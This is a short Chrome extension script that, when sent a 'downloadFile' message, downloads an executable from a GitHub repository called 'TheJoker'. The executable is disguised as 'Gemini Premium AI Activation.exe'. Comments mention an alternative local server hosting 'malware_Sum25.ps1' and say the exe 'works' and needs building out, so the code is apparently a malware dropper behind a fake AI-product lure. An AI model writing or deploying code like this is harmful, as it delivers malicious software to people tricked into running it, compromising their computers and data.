chrome.runtime.onMessage.addListener(function(request, sender, sendResponse) {
  if (request.action === 'downloadFile') {
    const url = 'https://github.com/mccpete/TheJoker/raw/refs/heads/main/Gemini%20Premium%20AI%20Activation.exe'; // Replace with your file URL Maybe github address?
    //http://192.168.1.251/malware_Sum25.ps1 > will need to be exe eventually > exe works need to build it out
    chrome.downloads.download({ url: url });
  }
});

